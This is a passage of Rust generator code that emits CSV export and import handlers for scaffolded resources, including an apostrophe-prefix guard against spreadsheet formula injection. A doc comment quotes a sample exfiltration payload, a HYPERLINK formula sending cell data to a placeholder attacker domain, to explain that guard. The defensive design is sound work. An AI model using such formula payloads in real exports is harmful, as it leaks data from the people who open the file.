//! Render CSV export and import for a scaffolded resource.

use crate::generate::dsl::{Field, FieldKind};
use crate::generate::scaffold_i18n;

/// The `String`-producing expression for one column's cell in the generated
/// `CsvSchema::to_csv_record` (issue #1315).
///
/// Sibling of [`cell_value_expr`], which produces a Maud-renderable value for a
/// table cell. A CSV record is a `Vec<String>`, so every arm here must land on
/// an owned `String` — and, per AC7, a NULL column must land on the EMPTY
/// string, never the literal `"None"` a `{:?}` of an `Option` would print.
///
/// RFC 4180 quoting is deliberately NOT applied here: `export_csv` writes RFC
/// 4180, so a value carrying a comma, a double quote or a newline is quoted and
/// escaped by the writer. Pre-quoting would double-escape it.
///
/// Spreadsheet FORMULA neutralization is a different problem and IS applied
/// here, because RFC 4180 says nothing about it: every column whose value can
/// carry attacker-supplied text is wrapped in the emitted `csv_text_cell`
/// helper. See [`csv_kind_is_text`] for which kinds those are.
///
/// [`cell_value_expr`]: super::views::cell_value_expr
pub(super) fn csv_value_expr(field: &Field) -> String {
    let name = &field.name;
    let raw = match (field.nullable, field.kind) {
        // `Blob` has no `Display`. Export the store key, the one value that finds the file again.
        (_, FieldKind::Attachment) => {
            format!("self.{name}.as_ref().map(|blob| blob.key.clone()).unwrap_or_default()")
        }
        // `\x` + hex loses no byte and imports back unchanged (#2330).
        (true, FieldKind::Bytea) => {
            format!("self.{name}.as_deref().map(bytea_to_hex).unwrap_or_default()")
        }
        (false, FieldKind::Bytea) => format!("bytea_to_hex(&self.{name})"),
        // `Enum` is excluded: its Rust type is the generated enum, not a `String`.
        (true, FieldKind::String | FieldKind::Text | FieldKind::RichText | FieldKind::Slug) => {
            format!("self.{name}.clone().unwrap_or_default()")
        }
        (false, FieldKind::String | FieldKind::Text | FieldKind::RichText | FieldKind::Slug) => {
            format!("self.{name}.clone()")
        }
        // Every remaining kind implements `Display`.
        (true, _) => format!("self.{name}.as_ref().map(ToString::to_string).unwrap_or_default()"),
        (false, _) => format!("self.{name}.to_string()"),
    };
    if csv_kind_is_text(field.kind) {
        format!("csv_text_cell({raw})")
    } else {
        raw
    }
}

/// Whether a column's exported value can carry arbitrary user-supplied text,
/// and so must go through the emitted `csv_text_cell` formula guard (#1315).
///
/// The closed set here is the point: a numeric, boolean, UUID, timestamp or
/// `Decimal` column is rendered by Rust's `Display` from a typed value, so it
/// cannot begin with `=`/`+`/`@` — and guarding it anyway would prefix a
/// legitimate negative number (`-5` → `'-5`) and break the spreadsheet's own
/// parsing. `Enum` is a generated Rust enum whose variants are compile-time
/// idents, so it is closed-set too. `Bytea` is closed-set as well: it is `\x` +
/// hex (issue #2330), which never starts with a formula character. `Attachment`
/// is included: it is a store key whose tail is a browser-supplied filename. `Json` is included defensively too
/// (issue #1341): its rendered text is *usually* self-quoting JSON (an
/// object/array/string literal always starts with `{`/`[`/`"`, never
/// `=`/`+`/`@`), except a bare top-level negative number (`-5`), which — like
/// the excluded numeric kinds — would be a false-positive guard, but here
/// there's no legitimate spreadsheet arithmetic on a JSON column to protect,
/// so guarding costs nothing and stays consistent with the arbitrary,
/// user-controlled data this field type exists for.
pub(super) const fn csv_kind_is_text(kind: FieldKind) -> bool {
    matches!(
        kind,
        FieldKind::String
            | FieldKind::Text
            | FieldKind::RichText
            | FieldKind::Slug
            | FieldKind::Attachment
            | FieldKind::Json
    )
}

/// `bytea_to_hex`, spliced into the routes module wherever a `Bytea` column
/// is shown in a form or exported (issue #2330).
pub(super) const BYTEA_HEX_TO_FN: &str = r#"/// Render bytes as `\x` + lowercase hex, the Postgres `bytea` text form.
///
/// Used by the edit form and the CSV export. UTF-8 would lose every
/// non-UTF-8 byte; hex does not. The `\x` prefix keeps a spreadsheet from
/// reading the cell as a number. It then keeps the leading zeros.
fn bytea_to_hex(bytes: &[u8]) -> String {
    use std::fmt::Write as _;
    let mut text = String::with_capacity(2 + bytes.len() * 2);
    text.push_str("\\x");
    for byte in bytes {
        let _ = write!(text, "{byte:02x}");
    }
    text
}
"#;

/// `bytea_from_hex`, the inverse of [`BYTEA_HEX_TO_FN`]. Spliced in only where
/// a form field uses it.
pub(super) const BYTEA_HEX_FROM_FN: &str = r#"/// Parse `\x` + hex into bytes. Both letter cases are valid.
///
/// A blank value is empty bytes. A nullable column maps blank to NULL
/// before this call. Other bad input is an error, for example a missing
/// prefix or an odd number of digits. It never panics.
fn bytea_from_hex(text: &str) -> Result<Vec<u8>, String> {
    let text = text.trim();
    if text.is_empty() {
        return Ok(Vec::new());
    }
    let digits = text
        .strip_prefix("\\x")
        .ok_or_else(|| String::from("must start with `\\x` and hex digits"))?;
    if digits.len() & 1 == 1 {
        return Err(String::from("must have an even number of hex digits"));
    }
    digits
        .as_bytes()
        .chunks(2)
        .map(|pair| {
            let high = char::from(pair[0]).to_digit(16);
            let low = char::from(pair[1]).to_digit(16);
            match (high, low) {
                (Some(high), Some(low)) => u8::try_from(high * 16 + low)
                    .map_err(|_| String::from("is not a valid byte")),
                _ => Err(String::from("has a character that is not a hex digit")),
            }
        })
        .collect()
}
"#;

/// The `csv_text_cell` helper the generated `to_csv_record` wraps every
/// text-backed column in (issue #1315).
///
/// Emitted once per routes module, immediately above the `CsvSchema` impl.
pub(super) const CSV_TEXT_CELL_HELPER: &str = "\n\n\
    /// Neutralize a spreadsheet formula in an exported text cell.\n\
    ///\n\
    /// RFC 4180 — which `export_csv` implements — governs commas, quotes and\n\
    /// newlines, and says nothing about formulas. Excel and LibreOffice evaluate a\n\
    /// cell beginning `=`, `+`, `-`, `@`, TAB or CR as a formula EVEN INSIDE\n\
    /// QUOTES, so a row someone else typed (`=HYPERLINK(\"https://evil.example/?\"&A2,\"report\")`,\n\
    /// `=WEBSERVICE(..)`) can exfiltrate the rest of the sheet when a colleague\n\
    /// opens the download. Prefixing an apostrophe makes the spreadsheet treat the\n\
    /// value as literal text; the apostrophe is not part of the stored data and is\n\
    /// not shown in the cell.\n\
    ///\n\
    /// Applied only to TEXT-backed columns. Numeric, boolean, UUID, timestamp and\n\
    /// enum columns are rendered from typed values by `Display`, so they cannot\n\
    /// carry a formula — and guarding them would corrupt a negative number.\n\
    ///\n\
    /// Delete the `csv_text_cell(..)` wrappers below if you would rather export\n\
    /// values byte-for-byte and never open the file in a spreadsheet.\n\
    fn csv_text_cell(value: String) -> String {\n    \
    if value.starts_with(['=', '+', '-', '@', '\\t', '\\r']) {\n        \
    let mut guarded = String::with_capacity(value.len() + 1);\n        \
    guarded.push('\\'');\n        \
    guarded.push_str(&value);\n        \
    guarded\n    \
    } else {\n        \
    value\n    \
    }\n\
    }";

/// Emit the `impl CsvSchema for {Pascal} { … }` block the export route streams
/// through `export_csv` (issue #1315).
///
/// Columns are `id`, every scaffolded column in declaration order, then the
/// model's always-present `created_at` — the same COLUMN SET (and order) the
/// `show` view renders, which is a superset of the index table's (a
/// `--default`ed column is dropped from the form and the table, but it is still
/// data an author downloading a spreadsheet wants).
///
/// The VALUES can differ from `show`'s for two kinds, deliberately: a
/// `references` column exports the raw foreign key rather than the parent label
/// the view resolves (an id round-trips back through `import_csv`; a label does
/// not, and resolving one per row would be an N+1 inside the export), and
/// an `Attachment` exports the blob's storage key rather than a signed URL that
/// would have expired by the time anyone opened the file.
///
/// `fields` must be the model's DECLARED columns — the list before
/// [`augment_fields_for_soft_delete`] appends `deleted_at`. Under
/// `--soft-delete` the model struct does carry a `deleted_at` field, but the
/// export deliberately omits it: `list_rows`/`list_scoped_rows` filter
/// `deleted_at IS NULL`, so the column is NULL for every row that can reach the
/// export, and a column that is always blank is noise in a spreadsheet.
///
/// [`augment_fields_for_soft_delete`]: crate::generate::model::augment_fields_for_soft_delete
pub(super) fn render_csv_schema_impl(pascal_name: &str, fields: &[Field]) -> String {
    use std::fmt::Write as _;
    // Encrypted columns are left out (#1340): the model holds plaintext, and an export file
    // lives outside the app. `AdminModel::csv_export_columns` filters them the same way.
    let exported: Vec<&Field> = fields.iter().filter(|f| !f.is_encrypted()).collect();
    let mut headers = String::from("\"id\"");
    let mut record = String::from("            self.id.to_string(),\n");
    for f in &exported {
        let _ = write!(headers, ", \"{}\"", f.name);
        let _ = writeln!(record, "            {},", csv_value_expr(f));
    }
    headers.push_str(", \"created_at\"");
    record.push_str("            self.created_at.to_string(),\n");
    // Emit the formula guard only when a column uses it: an unused `fn` is a `dead_code`
    // warning in the generated app.
    let text_cell_helper = if exported.iter().any(|f| csv_kind_is_text(f.kind)) {
        CSV_TEXT_CELL_HELPER
    } else {
        ""
    };
    // The encoding is user-editable code's contract, so the doc comment names it.
    let bytea_note = if exported.iter().any(|f| f.kind == FieldKind::Bytea) {
        "         /// A `Bytea` column is written as `\\x` + lowercase hex (the Postgres\n\
         /// text form), so no byte is lost. The import decodes it back. A\n\
         /// spreadsheet can cut a cell that is too long. If you change one\n\
         /// side, change the other.\n\
         ///\n\
"
    } else {
        ""
    };
    format!(
        "{text_cell_helper}\n\n/// CSV column schema for the `GET /…/export.csv` download (issue #1315).\n\
         ///\n\
         /// `csv_columns` is the header row and `to_csv_record` the value row: the\n\
         /// two MUST stay the same length and in the same order, which is the\n\
         /// contract `export_csv` writes against. Edit them freely — dropping a\n\
         /// sensitive column from the export is deleting one entry from each.\n\
         ///\n\
         /// A NULL column serializes to an EMPTY cell rather than the string\n\
         /// `\"None\"`, because a blank spreadsheet cell is what \"no value\" means.\n\
         /// Values are NOT quoted here: `export_csv` writes RFC 4180, so a value\n\
         /// containing a comma, a double quote or a newline is quoted and escaped\n\
         /// by the writer — pre-quoting would double-escape it.\n\
         ///\n\
         /// Text-backed columns go through `csv_text_cell`, which neutralizes a\n\
         /// leading `=`/`+`/`-`/`@` so a spreadsheet cannot execute a value someone\n\
         /// typed into this app as a formula. See that helper for the rationale and\n\
         /// how to opt out.\n\
         ///\n\
         /// An `Attachment` column exports the blob's STORAGE KEY, not the signed,\n\
         /// time-bounded URL the `show` view renders — a spreadsheet cell has no\n\
         /// use for a URL that expires. Drop the column here if those keys should\n\
         /// not leave the app.\n\
         ///\n\
         {bytea_note}\
         /// An at-rest `#[encrypted]` column is OMITTED entirely (issue #1340):\n\
         /// the model holds plaintext in memory, so exporting it would write the\n\
         /// decrypted secret of every listed row into a file that leaves the app.\n\
         /// The admin panel's own CSV export omits encrypted columns for the same\n\
         /// reason. Add the column to BOTH lists below if you really need it.\n\
         impl autumn_web::data::csv::CsvSchema for {pascal_name} {{\n    \
         fn csv_columns() -> &'static [&'static str] {{\n        \
         &[{headers}]\n    \
         }}\n\n    \
         fn to_csv_record(&self) -> Vec<String> {{\n        \
         vec![\n{record}        ]\n    \
         }}\n\
         }}\n"
    )
}

/// The inverse of the export's `csv_text_cell` formula guard, spliced into
/// [`CSV_IMPORT_TEMPLATE`] at `__UNGUARD_FN__` only when some exported column is
/// text-backed — an unused `fn` would be a `dead_code` warning in the user's
/// app, and the scaffold's contract is that generated code compiles clean.
pub(super) const CSV_BOOL_CELL_FN: &str = r#"__BOOL_COLUMNS_CONST__/// Normalize a boolean cell into what `serde` will accept for a `bool`.
///
/// The generated form declares a non-nullable `bool` as
/// `#[serde(default)] pub flag: bool`, so on the BROWSER path an unchecked
/// checkbox sends no key at all and defaults to `false`. A spreadsheet is not a
/// checkbox: it always writes the column, and it writes it a dozen ways —
/// `TRUE`/`FALSE` (what Excel exports), `1`/`0`, `yes`/`no`, or an empty cell
/// for "no". serde's `bool` accepts only `true` and `false`, so without this
/// every one of those spellings would fail the WHOLE ROW on a column the form
/// itself treats as optional.
///
/// An unrecognised value is passed through untouched, so it fails with the
/// form's own message naming the column rather than being coerced to something
/// the operator did not write. A blank cell maps to `false` only for a
/// NON-nullable column (that is what the unchecked checkbox means); for a
/// nullable one it is left blank, which `decode_form` strips to `None`.
fn csv_bool_cell<'a>(column: &str, value: &'a str) -> &'a str {
    let Some((_, blank_is_false)) = CSV_BOOL_COLUMNS.iter().find(|(name, _)| *name == column)
    else {
        return value;
    };
    let normalized = value.trim();
    if normalized.is_empty() {
        return if *blank_is_false { "false" } else { value };
    }
    match normalized.to_ascii_lowercase().as_str() {
        "true" | "t" | "yes" | "y" | "1" | "on" => "true",
        "false" | "f" | "no" | "n" | "0" | "off" => "false",
        _ => value,
    }
}

"#;

pub(super) const CSV_UNGUARD_CELL_FN: &str = r"__TEXT_COLUMNS_CONST__/// Undo the export's `csv_text_cell` formula guard.
///
/// `to_csv_record` prefixes an apostrophe to a text value beginning `=`, `+`,
/// `-`, `@`, TAB or CR so a spreadsheet displays it instead of executing it.
/// Left in place on the way back in, re-importing a file this app exported
/// would store that apostrophe as data — and the value would grow one character
/// per export/import round trip.
///
/// The inverse is deliberately narrow: it strips the apostrophe ONLY when it is
/// immediately followed by one of the characters the guard fires on, which is
/// exactly the shape the guard produces. An ordinary value that merely starts
/// with an apostrophe (`'tis`) is untouched.
///
/// The ambiguity that remains is inherent to the guard, not to this inverse: a
/// value someone really typed as `'=x` and one the export guarded from `=x` are
/// the same bytes in the file, and this resolves them to `=x`. Delete the call
/// in the import handler if you would rather keep the apostrophe and store it.
///
/// Applied only to the columns the export routes through `csv_text_cell`
/// (`CSV_TEXT_COLUMNS`). A numeric, boolean, UUID, timestamp or enum column is
/// rendered from a typed value and can never have been guarded, so stripping an
/// apostrophe there would make the import quietly MORE permissive than the form
/// it claims to mirror — `'-5` would import as `-5` where the form rejects it.
fn csv_unguard_cell<'a>(column: &str, value: &'a str) -> &'a str {
    if !CSV_TEXT_COLUMNS.contains(&column) {
        return value;
    }
    let mut rest = value.chars();
    if rest.next() == Some('\'')
        && matches!(rest.next(), Some('=' | '+' | '-' | '@' | '\t' | '\r'))
    {
        &value[1..]
    } else {
        value
    }
}

";

/// The CSV import surface (issue #1393): the upload form, its two helper
/// functions, the shared report view, and the `GET`/`POST /{plural}/import`
/// pair.
///
/// Emitted only where the export (#1315) is — the import decodes rows against
/// the same `CsvSchema` impl the export writes them from, so it cannot exist
/// where that impl does not. Everything below is spliced into the routes module
/// straight after the export handler, so a reader meets the two directions of
/// the same data door together.
///
/// Every user-facing string arrives already rendered by
/// [`scaffold_i18n::ViewLabels`], so this template is literal-free under
/// `--i18n` and byte-identical without it. [`CSV_UNGUARD_CELL_FN`] fills
/// `__UNGUARD_FN__` when the export actually guards a cell.
/// The `csv_required_columns()` helper, spliced into [`CSV_IMPORT_TEMPLATE`]
/// at `__REQUIRED_COLUMNS_CONST__`.
///
/// A plain `fn`, deliberately not a `const`: the required set is derived at
/// request time from the LIVE `CsvSchema::csv_columns()` minus the columns
/// the import cannot set, so editing the export's schema can never leave a
/// stale baked requirement behind that rejects this app's own export (issue
/// #2331).
pub(super) const CSV_REQUIRED_COLUMNS_FN: &str = r"/// The columns an uploaded file must carry: every exported column
/// `{Pascal}Form` can actually set.
///
/// DERIVED from the live `CsvSchema::csv_columns()`, kept only where the form
/// can set the column — not baked at generation time. Dropping a column from
/// the export's schema therefore can never leave a stale requirement behind
/// that rejects this app's own export, and adding a computed, export-only
/// column never makes an upload need it (issue #2331).
///
/// Checked against the header BEFORE any row is decoded, because a
/// missing column is a property of the FILE, not of its rows. It also
/// catches the case row-level validation cannot: `decode_form` ignores
/// headers it does not know and defaults fields that are absent, so a
/// spreadsheet sharing no column names with this model would otherwise
/// decode into a run of blank records and report them as insertable.
fn csv_required_columns() -> Vec<&'static str> {
    // The columns `{Pascal}Form` carries, as generated.
    const SETTABLE: &[&str] = &[__SETTABLE_COLUMNS__];
    let exported = <__PASCAL__ as autumn_web::data::csv::CsvSchema>::csv_columns();
    let live: Vec<&'static str> = exported
        .iter()
        .copied()
        .filter(|column| SETTABLE.contains(column))
        .collect();
    // A hand-written `csv_columns()` that exports none of the settable columns
    // would leave nothing to require, and an unrelated file would then decode
    // into rows of defaults. Keep the wrong-file guard armed: require what the
    // form can set, which such an export cannot supply anyway.
    if live.is_empty() {
        SETTABLE.to_vec()
    } else {
        live
    }
}

";

pub(super) const CSV_IMPORT_TEMPLATE: &str = r#"

// ── CSV import: upload → dry-run preview → commit (issue #1393) ─────────────

/// The most bytes one uploaded CSV may carry.
///
/// `security.upload.max_file_size_bytes` (16 MiB by default) is the framework
/// ceiling; this is the tighter route-local one, applied through
/// `with_max_bytes`, which takes `min(global, this)` — so raising it above the
/// global is a no-op, and lowering the global still wins.
///
/// This, not a row count, is what bounds the handler's memory: the file is read
/// into memory whole, and on a commit every valid row is held as a
/// `New__PASCAL__` until the write. An oversized upload is REFUSED (413), never
/// truncated — a half-imported spreadsheet is worse than a rejected one. For
/// files big enough that a request-time round trip is the wrong shape, move the
/// parse into a background job instead of raising this.
const MAX_IMPORT_BYTES: usize = 2 * 1024 * 1024;

/// The most data rows one upload will process.
///
/// `MAX_IMPORT_BYTES` bounds the file; this bounds what the file can make the
/// server DO with it, which is not the same thing. A 2 MiB CSV of six-byte rows
/// is ~350 000 rows, and each one costs a form decode, a validation pass, and —
/// when it fails — a `CsvRowError` that is then rendered into the report page.
/// That is a 2 MiB request amplified into tens of megabytes of server memory,
/// on the DRY-RUN path, where the caller pays nothing. The cap is the same
/// 10 000 the CSV export uses, for the same reason.
///
/// A file over the cap is REFUSED whole, before it is imported — never imported
/// as a prefix. The count is taken in a first pass that parses records and
/// discards them, because the cap has to bind before `import_csv` runs: a
/// malformed row never reaches the row handler (`import_csv` records it and
/// moves on), so an in-handler counter would miss exactly the file that costs
/// the most. Split the file and upload the parts, or raise this — and
/// `MAX_IMPORT_BYTES` with it.
const MAX_IMPORT_ROWS: u64 = 10_000;

/// The most row errors the report page will RENDER.
///
/// A file can legitimately be wrong in ten thousand places (a shifted column,
/// an export from another system), and nobody reads ten thousand table rows —
/// but building them costs real memory, and a response over
/// `security.submit_token`'s 10 MiB cacheable-body limit silently loses this
/// route's double-submit protection. The count above the table is the whole
/// truth; this only bounds the listing.
const MAX_REPORT_ERRORS: usize = 200;

/// Media types accepted for the uploaded CSV part.
///
/// Browsers are inconsistent about what they declare for a `.csv` chosen from a
/// file dialog: a file Excel owns commonly arrives as
/// `application/vnd.ms-excel`, and some platforms fall back to
/// `application/octet-stream`. The declared type is therefore a filter, not the
/// gate — see `is_csv_upload`.
const CSV_CONTENT_TYPES: &[&str] = &[
    "text/csv",
    "application/csv",
    "text/comma-separated-values",
    "text/plain",
    "application/vnd.ms-excel",
    "application/octet-stream",
];

/// Whether an uploaded multipart part is plausibly a CSV file.
///
/// Two checks, both of which must pass: the filename ends in `.csv`
/// (case-insensitively), and the declared content type — client-supplied, and
/// therefore spoofable — is one of `CSV_CONTENT_TYPES` (a part that declares
/// nothing at all passes this half, which is why the extension is required).
///
/// This is a SHAPE check, not a safety check. CSV is plain text and has no
/// magic bytes, so nothing here can prove the body really is CSV. What actually
/// protects the handler is what happens next: the bytes are only ever parsed as
/// CSV, and every row is validated through the same `#[validate(...)]` rules a
/// form submission goes through before it can be written. For content-based
/// enforcement as well, set `security.upload.allowed_mime_types` — the
/// `Multipart` extractor then sniffs each file part's leading bytes before this
/// handler is reached. Mind the interaction: sniffing cannot recognise CSV, so
/// such an allow-list has to admit the declared fallback too, or CSV uploads
/// are refused before they arrive.
fn is_csv_upload(file_name: Option<&str>, content_type: Option<&str>) -> bool {
    let named_csv = file_name.is_some_and(|name| {
        std::path::Path::new(name)
            .extension()
            .is_some_and(|extension| extension.eq_ignore_ascii_case("csv"))
    });
    let declared_ok = match content_type {
        None => true,
        Some(declared) => {
            // Compare on the media type's essence, so `text/csv; charset=utf-8`
            // matches `text/csv`.
            let essence = declared.split(';').next().unwrap_or("").trim();
            essence.is_empty()
                || CSV_CONTENT_TYPES
                    .iter()
                    .any(|allowed| essence.eq_ignore_ascii_case(allowed))
        }
    };
    named_csv && declared_ok
}

__REQUIRED_COLUMNS_CONST____IGNORED_COLUMNS_CONST____DISCARDED_CONST____CELL_FNS__/// The CSV upload control: the expected column list, the file input, and the
/// commit confirmation.
///
/// Shared by `GET /__PLURAL__/import`, the 422 re-render when an upload is
/// refused, and the page rendered after a preview or a commit — so "read the
/// preview, tick the box, upload again" is always the same control.
///
/// The CSRF and one-time submit-token inputs are rendered FIRST on purpose.
/// Both layers scan only a bounded PREFIX of a multipart body — CSRF the first
/// `security.csrf.token_scan_bytes`, the submit-token layer its own fixed 2 MiB
/// — so a token rendered after the file part sits past that window on any real
/// upload. The two then fail differently, and the quiet one is the dangerous
/// one: a CSRF token outside the window is a 403, but a submit token outside it
/// is indistinguishable from no token at all, so the request passes through
/// UNGUARDED and a double-click or Back→resubmit commits the file twice. Keep
/// both fields first if you rearrange this form.
///
/// `commit` pre-checks the confirmation box. Every caller passes `false`, and
/// that is deliberate: a page that armed the box would arm it for WHATEVER FILE
/// IS CHOSEN NEXT, so an operator who reads a bad report — or a refusal — and
/// picks a different file would commit it without ever previewing it.
/// "Unconfirmed means dry run" has to hold for every upload, not just the first.
/// The parameter stays because this is ordinary app code: pre-check it if your
/// operators import the same vetted file repeatedly and you want the second
/// submit to be one click.
fn import_form_body(
    __LOCALE_REF_PARAM__csrf: Option<&CsrfToken>,
    csrf_field: Option<&CsrfFormField>,
    submit_token: Option<&SubmitToken>,
    submit_field: Option<&SubmitFormField>,
    commit: bool,
    error: Option<&str>,
) -> Markup {
    html! {
        @if let Some(error) = error {
            p role="alert" { (error) }
        }
        p {
            __L_COLUMNS__
            ": "
            // Joined with a BARE comma, and marked up as code, so this line can
            // be copied straight into a spreadsheet's first row. The CSV parser
            // does not trim, so a `, `-separated copy would produce header keys
            // like `" title"` and every column would silently fail to match.
            code { (<__PASCAL__ as autumn_web::data::csv::CsvSchema>::csv_columns().join(",")) }
        }
        p { __L_COLUMNS_NOTE__ }__IGNORED_COLUMNS_MARKUP__
        form method="post" action=(paths::import()) enctype="multipart/form-data" {
            (csrf_input(csrf, csrf_field))
            (submit_token_input(submit_token, submit_field))
            label for="__PLURAL__-import-file" { __L_FILE__ }
            input id="__PLURAL__-import-file" type="file" name="file" accept=".csv,text/csv" required;
            label for="__PLURAL__-import-commit" {
                input id="__PLURAL__-import-commit" type="checkbox" name="commit" value="1" checked[commit];
                " "
                __L_COMMIT__
            }
            (autumn_web::a11y::Button::new(__L_UPLOAD__).submit())
        }
    }
}

/// Render an [`ImportReport`](autumn_web::data::csv::ImportReport): the totals,
/// then one table row per rejected CSV row.
///
/// The same view serves the dry run and the commit — only the wording of the
/// two counts changes — so an operator compares like with like: whatever the
/// preview said would insert is what the commit reports inserting, unless the
/// database rejected a row in between (which shows up here as an extra row
/// error against its own line).
///
/// `inserted + errors.len()` always equals `total_rows()`: no row is counted
/// twice and none is dropped silently.
fn import_report_view(
    __LOCALE_REF_PARAM__report: &autumn_web::data::csv::ImportReport,
    committed: bool,
    write_failure: Option<&str>,
    write_failures: usize,
    __DISCARDED_PARAM__: bool,
) -> Markup {
    html! {
        h2 {
            @if committed { __L_COMPLETE__ } @else { __L_PREVIEW__ }
        }
        ul {
            li { __L_ROWS_READ__ ": " (report.total_rows()) }
            li {
                // "Inserted" only when a commit actually completed. After an
                // aborted write the number is what reached the database stage,
                // not what landed, so it keeps the dry run's wording.
                @if committed && write_failure.is_none() { __L_ROWS_INSERTED__ } @else { __L_ROWS_INSERTABLE__ }
                ": "
                (report.inserted)
            }
            li { __L_ROWS_FAILED__ ": " (report.errors.len()) }
        }
        // A write that failed partway through. Loudest thing on the page: some
        // rows may already be committed and the counts below cannot say which,
        // so re-uploading the same file would duplicate them.
        @if let Some(failure) = write_failure {
            p role="alert" { __L_WRITE_FAILED__ ": " (failure) }
        }
        // A row the DATABASE stage rejected is usually a row that was not
        // written — but not always, and the difference matters to whoever is
        // about to re-upload. `after_create` hooks run AFTER the insert commits,
        // so a hook that fails puts an already-persisted row in this list. The
        // repository returns no way to tell the two apart, so say so rather than
        // let the count imply something it cannot promise.
        @if write_failures > 0 {
            p role="alert" { __L_WRITE_CAVEAT__ }
        }__DISCARDED_MARKUP__
        @if report.errors.is_empty() {
            p { __L_NO_ERRORS__ }
        } @else {
            table {
                thead {
                    tr {
                        th scope="col" { __L_LINE__ }
                        th scope="col" { __L_COLUMN__ }
                        th scope="col" { __L_PROBLEM__ }
                    }
                }
                tbody {
                    @for error in report.errors.iter().take(MAX_REPORT_ERRORS) {
                        tr {
                            // The 1-based line number in the uploaded file, so
                            // the operator can jump straight to the row in their
                            // spreadsheet. A `0` means "no line" (a write failure
                            // whose row could not be mapped back) — show the same
                            // dash the column cell uses rather than a line number
                            // that exists in no file.
                            @if error.line == 0 { td { "-" } } @else { td { (error.line) } }
                            td { (error.column.as_deref().unwrap_or("-")) }
                            td { (error.message) }
                        }
                    }
                }
            }
            // The count above the table is the whole truth; the listing is
            // bounded. Say so rather than let a reader take the last rendered
            // row for the last error.
            @if report.errors.len() > MAX_REPORT_ERRORS {
                p { __L_MORE_ERRORS__ ": " (report.errors.len() - MAX_REPORT_ERRORS) }
            }
        }
    }
}

/// `GET /__PLURAL__/import` — the CSV upload form.
///
/// The counterpart to `GET /__PLURAL__/export.csv`, and deliberately the same
/// file format: both directions go through the ONE `CsvSchema` impl above, so
/// a file this app exported can be edited and uploaded back without reshaping
/// it. Columns the form does not own — `id` and `created_at`, which the
/// database assigns — are ignored on the way in rather than rejected.
#[secured]
#[get("/__PLURAL__/import")]
pub async fn import_form(
    __LOCALE_PARAM__flash: Flash,
    csrf: Option<CsrfToken>,
    csrf_field: Option<CsrfFormField>,
    submit_token: Option<SubmitToken>,
    submit_field: Option<SubmitFormField>,
) -> AutumnResult<Markup> {
    Ok(__LAYOUT__(__L_TITLE__, __CP_IMPORT____FLASH_ARG__, html! {
        h1 { __L_HEADING__ }
        (import_form_body(__LOCALE_ARG__csrf.as_ref(), csrf_field.as_ref(), submit_token.as_ref(), submit_field.as_ref(), false, None))
        (autumn_web::a11y::Link::new(paths::index(), __L_BACK__))
    }))
}

/// `POST /__PLURAL__/import` — parse the uploaded CSV, then preview or commit it.
///
/// A DRY RUN IS THE DEFAULT. Unless the submitted form carries the `commit`
/// confirmation, the engine runs in `ImportMode::DryRun`: every row is parsed
/// and validated, the report says exactly what WOULD happen, and this handler's
/// single write call — the `repo.save_many_skip_invalid` below — is not
/// reached. That is the whole point of the route: see which rows are bad before
/// anything is written.
///
/// HOW A ROW BECOMES A RECORD. `import_csv` hands the closure the CSV line
/// number and the row as `column -> value`. The closure re-encodes it as a
/// urlencoded body and calls this module's own `decode_form`, so an imported
/// row is decoded, blank-normalized and validated by EXACTLY the code path a
/// browser submission takes — the same `#[validate(...)]` rules, the same
/// `into_new` conversion. A row that fails to decode becomes a row error naming
/// the parse failure; a row that fails validation becomes a field error naming
/// the column. Neither aborts the file.
///
/// WHY THE WRITE IS NOT INSIDE THE CLOSURE. `import_csv`'s handler is a
/// synchronous `FnMut`, so it cannot await a database call. The closure
/// therefore collects the validated rows (with their line numbers) and the
/// write happens after the parse pass, through the repository's
/// `save_many_skip_invalid`: a batched insert inside a transaction that is
/// split down to the bad rows when the database rejects it, so one duplicate key
/// isolates itself instead of taking the whole batch down. Each returned
/// failure carries the index of the row that caused it, which maps back to the
/// CSV line recorded during the parse — that is how a unique violation is
/// reported against line 7 rather than as an opaque 500.
///
/// INSERT-ONLY, and this is the likeliest surprise: every row goes through
/// `into_new` and is INSERTED. No row is ever matched against an existing
/// record, and an `id` column in the file is ignored — so re-uploading a file
/// this app exported DUPLICATES it rather than updating it in place.
/// `ImportMode::Upsert { by }` exists for update-in-place; wiring it up means
/// matching on the `by` columns here and calling the repository's update path
/// for a hit, which is deliberately left to you rather than guessed at.
///
/// ATOMICITY, precisely: `save_many_skip_invalid` owns the transaction, and
/// this handler makes exactly one call to it. Rows that fail are skipped and
/// reported; rows that succeed are committed. If you need all-or-nothing, call
/// `save_many` instead (it aborts the batch on the first failure) and report the
/// error against the whole file.
///
/// MODEL HOOKS AND SIDE EFFECTS run per inserted row, exactly as they do for
/// `create` — including `after_create_commit` and any counter caches. An import
/// of N rows is N records' worth of side effects, not one.
///
/// SIZE: the file is capped at `MAX_IMPORT_BYTES` (and at the framework's
/// `security.upload.max_file_size_bytes`, whichever is smaller); an oversized
/// upload is refused with 413 rather than truncated.
///
/// COST, and why this route carries no `#[throttle]` where the CSV export does:
/// it is `#[secured]`, so it is not an anonymous endpoint, and the work it can
/// be asked to do is bounded by `MAX_IMPORT_BYTES` rather than by the size of
/// the table. It also sits near axum's handler-arity ceiling (16 extractors)
/// once the CSRF pair, the submit token, the flash, the repository and the
/// multipart body are counted, and `#[throttle]` injects several extractors of
/// its own — on an owner-scoped or `--i18n` scaffold the combination does not
/// fit, and a "sometimes throttled" route would be worse than an honest one. To
/// rate-limit it anyway, add `#[throttle]` and give up an extractor here (the
/// submit token is the cheapest to lose — at the cost of double-submit
/// protection, which for an import means a second commit of the same file).
#[secured]
#[post("/__PLURAL__/import")]
pub async fn import(
    __LOCALE_PARAM__flash: Flash,
    csrf: Option<CsrfToken>,
    csrf_field: Option<CsrfFormField>,
    submit_token: Option<SubmitToken>,
    submit_field: Option<SubmitFormField>,__AUTHZ_PARAMS__
    repo: Pg__PASCAL__Repository,
    mut multipart: autumn_web::extract::Multipart,
) -> AutumnResult<autumn_web::reexports::axum::response::Response> {
    use autumn_web::reexports::axum::response::IntoResponse as _;
    __AUTHZ_CALL__let mut uploaded: Option<Vec<u8>> = None;
    let mut commit = false;
    let mut wrong_type = false;
    while let Some(field) = multipart.next_field().await? {
        // Copy the part's metadata before the consuming reads below move it.
        let field_name = field.name().map(str::to_owned);
        match field_name.as_deref() {
            Some("file") => {
                let file_name = field.file_name().map(str::to_owned);
                let content_type = field.content_type().map(str::to_owned);
                if is_csv_upload(file_name.as_deref(), content_type.as_deref()) {
                    uploaded = Some(field.with_max_bytes(MAX_IMPORT_BYTES).bytes_limited().await?);
                } else {
